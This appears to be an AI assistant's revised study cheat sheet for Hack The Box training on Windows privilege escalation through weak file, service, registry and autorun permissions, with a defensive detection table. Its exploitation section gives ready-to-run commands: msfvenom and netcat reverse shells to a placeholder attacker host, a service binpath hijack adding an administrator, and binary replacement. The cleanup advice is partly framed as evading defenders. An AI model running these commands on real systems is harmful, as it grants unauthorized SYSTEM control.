Here is the corrected and improved version of your cheat sheet. I fixed the major mistakes (like the copy-pasted Unquoted Service Path exploit), removed the irrelevant "keyword search" section, and aligned all commands and concepts directly with the lecture you provided. 

It is formatted to be clean, Obsidian-friendly, and highly actionable for your HTB studies.

---

```markdown
tags:
  - cpts
  - penetration-testing
  - weak-permissions-privilege-escalation
  - windows
date: "2023-10-15"
status: complete
difficulty: intermediate

# Weak Permissions Privilege Escalation

> **🎯 Objective:** Exploit misconfigured permissions on files, services, or registry keys to execute code as `NT AUTHORITY\SYSTEM` or escalate to Administrator.

---

## 📋 Overview

Windows services typically run with `SYSTEM` privileges. If a standard user can manipulate a service's binary, configuration, or registry keys, they can hijack it to run malicious code. These flaws are common in third-party, open-source, or custom software.

**Key Attack Vectors:**
1. Permissive File System ACLs (Overwriting the binary)
2. Weak Service Permissions (Modifying the `binpath`)
3. Unquoted Service Paths (DLL/Executable hijacking via path parsing)
4. Permissive Registry ACLs (Modifying the `ImagePath`)
5. Modifiable Registry Autoruns (Hijacking startup programs)

---

## 🔍 Phase 1: Discovery & Enumeration

### Automated Enumeration
```powershell
# Check for modifiable service binaries and weak service permissions
.\SharpUp.exe audit
```

### Manual Enumeration Commands

**1. Check File System Permissions (ACLs)**
```cmd
icacls "C:\Program Files (x86)\PCProtect\SecurityService.exe"
```
> [!SUCCESS] Look for: `Everyone:(F)`, `BUILTIN\Users:(F)`, or `(M)` (Modify)

**2. Check Service Permissions**
```cmd
# -q (quiet), -u (suppress errors), -v (verbose), -c (service), -w (write access only)
accesschk.exe /accepteula -quvcw [SERVICE_NAME]
```
> [!SUCCESS] Look for: `SERVICE_ALL_ACCESS` or `SERVICE_CHANGE_CONFIG` for `Authenticated Users` or `BUILTIN\Users`.

**3. Check for Unquoted Service Paths**
```cmd
wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows\\" | findstr /i /v "\""
```
> [!SUCCESS] Look for paths with spaces that are NOT wrapped in quotes (e.g., `C:\Program Files\App\service.exe`).

**4. Check Registry Service Permissions**
```cmd
accesschk.exe /accepteula "YOUR_USERNAME" -kvuqsw hklm\System\CurrentControlSet\services
```
> [!SUCCESS] Look for: `KEY_ALL_ACCESS` or `KEY_SET_VALUE`.

**5. Check Autorun Programs**
```powershell
Get-CimInstance Win32_StartupCommand | select Name, command, Location, User | fl
```

---

## 💥 Phase 2: Exploitation

### Attack Vector 1: Permissive File System ACLs
*If you have write access to the service's actual `.exe` file.*
```cmd
# 1. Backup the original binary (optional but recommended for cleanup)
copy "C:\Program Files (x86)\PCProtect\SecurityService.exe" SecurityService.exe.bak

# 2. Generate malicious payload (on attack machine)
msfvenom -p windows/shell_reverse_tcp LHOST=ATTACK_IP LPORT=4444 -f exe > malicious.exe

# 3. Replace the service binary with the malicious one
copy /Y malicious.exe "C:\Program Files (x86)\PCProtect\SecurityService.exe"

# 4. Start the service to trigger the payload as SYSTEM
sc start SecurityService
```

### Attack Vector 2: Weak Service Permissions
*If you can change the service configuration (`binpath`), but not the file itself.*
```cmd
# 1. Change the binary path to execute a command (e.g., add user to admins)
sc config WindscribeService binpath="cmd /c net localgroup administrators htb-student /add"

# 2. Stop the service (required for the new config to take effect on next start)
sc stop WindscribeService

# 3. Start the service. (It will throw Error 1053, but the command WILL execute first)
sc start WindscribeService

# 4. Verify escalation
net localgroup administrators
```

### Attack Vector 3: Unquoted Service Paths
*If the path is unquoted, Windows tries to execute `.exe` files at every space in the path.*
*Example Path:* `C:\Program Files (x86)\System Explorer\service\SystemExplorerService64.exe`
*Windows tries:* `C:\Program.exe` ➔ `C:\Program Files.exe` ➔ `C:\Program Files (x86)\System.exe`
```cmd
# 1. Identify which parent directory you have write access to (using icacls)
icacls "C:\Program Files (x86)"

# 2. If writable, place a malicious executable named after the truncated path
# Example: If C:\Program Files (x86) is writable, create "System.exe" there
copy /Y malicious.exe "C:\Program Files (x86)\System.exe"

# 3. Restart the service or reboot the machine to trigger execution
sc stop SystemExplorerHelpService
sc start SystemExplorerHelpService
```
> [!WARNING] This is rarely exploitable on modern Windows because standard users rarely have write access to `C:\Program Files` or `C:\`. It usually requires a secondary misconfiguration.

### Attack Vector 4: Permissive Registry ACLs
*If you can modify the service's registry key directly.*
```powershell
# Change the ImagePath (registry equivalent of binpath) to a reverse shell or command
Set-ItemProperty -Path "HKLM:\SYSTEM\CurrentControlSet\Services\ModelManagerService" -Name "ImagePath" -Value "C:\Users\john\Downloads\nc.exe -e cmd.exe ATTACK_IP 443"

# Restart the service to trigger
sc stop ModelManagerService
sc start ModelManagerService
```

### Attack Vector 5: Modifiable Registry Autoruns
*If you can modify a program set to run at user logon.*
```powershell
# 1. Identify an autorun binary you have write access to, or modify the registry key
# 2. Replace the legitimate .exe with a malicious payload, OR change the registry path:
Set-ItemProperty -Path "HKU\S-1-5-21-...\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" -Name "Windscribe" -Value "C:\path\to\malicious.exe"

# 3. Wait for the target user (e.g., Administrator) to log in to trigger execution.
```

---

## 🧠 Phase 3: Post-Exploitation & Cleanup

Leaving broken services is a massive red flag. Always clean up to maintain stealth and system stability.

### Cleanup: Weak Service Permissions
```cmd
# 1. Revert the binpath to the original legitimate executable
sc config WindscribeService binpath="C:\Program Files (x86)\Windscribe\WindscribeService.exe"

# 2. Start the service normally to verify it works
sc start WindscribeService
sc query WindscribeService
```

### Cleanup: Permissive File System ACLs
```cmd
# Restore the original binary from your backup
copy /Y SecurityService.exe.bak "C:\Program Files (x86)\PCProtect\SecurityService.exe"
sc start SecurityService
```

---

## 🗺️ Exam Mental Model

```text
Weak Permissions 
 ├── File System ACLs      ➔ Replace .exe ➔ sc start
 ├── Service Permissions   ➔ sc config binpath ➔ sc stop/start
 ├── Unquoted Paths        ➔ Create malicious .exe in parent folder ➔ sc start/reboot
 ├── Registry ACLs         ➔ Set-ItemProperty ImagePath ➔ sc start
 └── Autorun Binaries      ➔ Replace .exe or edit Run key ➔ Wait for user logon
```

---

## 🛡️ Defensive Perspective

| Attack Vector | Detection (Windows Event Logs) | Mitigation |
|---|---|---|
| Permissive File ACLs | Event ID 4670 (Permissions changed), 4663 (Object access) | Implement least privilege; restrict `Users` group write access. |
| Weak Service Perms | Event ID 7040 (Service start type changed), 4656 (Handle requested) | Regular permission audits using `accesschk` or `SharpUp`. |
| Unquoted Paths | Event ID 4688 (Process creation with unexpected parent/path) | Always enclose service binary paths in quotes during installation. |
| Registry ACLs | Event ID 4657 (Registry value modified) | Restrict `KEY_SET_VALUE` permissions on `HKLM\...\Services`. |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. **Services run as SYSTEM**: They are the highest-value target for local PrivEsc.
> 2. **Error 1053 is normal**: When hijacking `binpath` with a simple command (like `net user`), the service *will* fail to start properly, but the command still executes. 
> 3. **Unquoted paths need write access**: Finding an unquoted path is useless unless you also have write permissions to one of the truncated parent directories.
> 4. **Always clean up**: Reset `binpath` or restore original binaries to avoid breaking the target system and alerting defenders.

---

## 🔗 Related Topics
- [[Windows Privilege Escalation Overview]]
- [[AlwaysInstallElevated]]
- [[Token Impersonation]]

---

## 🧪 Practice
- [ ] HTB Machine: [Relevant HTB Machine, e.g., "Forest" or "ServMon" if applicable, or generic Windows PrivEsc rooms]
- [ ] Reproduce the `sc config` binpath hijack manually without automated tools.
- [ ] Practice cleaning up a modified service and verifying it starts correctly.
```

### Key Fixes Made from Your Original Draft:
1. **Fixed Attack Vector 3 (Unquoted Paths)**: Your original draft accidentally copy-pasted the `sc config` commands into the Unquoted Paths section. I replaced it with the correct methodology (creating a malicious `.exe` at the truncated path).
2. **Removed Irrelevant Content**: Removed the "Keyword Search Strategy" (passwords, tokens, etc.) as that belongs in web application or source code review cheat sheets, not Windows permission escalation.
3. **Added Missing Vectors**: Added the explicit exploitation steps for **Registry ACLs** (`Set-ItemProperty`) and **Autoruns** (`Get-CimInstance`), which were in the lecture but missing from your exploit phase.
4. **Corrected WMIC Command**: Fixed the escaping in the `findstr` command for unquoted paths so it works properly in CMD.
5. **Refined Cleanup**: Grouped cleanup steps logically under Post-Exploitation, emphasizing *why* Error 1053 happens and why restoring the service is critical.